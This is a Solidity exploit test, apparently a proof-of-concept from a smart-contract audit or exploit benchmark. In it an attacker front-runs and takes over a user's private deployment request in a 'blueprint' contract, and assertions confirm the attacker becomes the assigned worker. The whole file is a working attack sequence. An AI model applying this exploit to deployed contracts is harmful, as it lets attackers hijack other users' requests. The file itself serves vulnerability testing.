// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0x1234567890123456789012345678901234567890);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address attacker = address(0xBAD0000000000000000000000000000000000000);

        _victim(worker);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid = keccak256("L03-private-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, worker, serverURL);

        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, reqId
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerStealsPrivateDeployment", address(blueprint), data);
        assertTrue(ok, "attacker could not steal private deployment request");

        (, address assigned) = blueprint.requestDeploymentStatus(reqId);
        assertEq(assigned, attacker, "attacker is not assigned worker");
    }
}
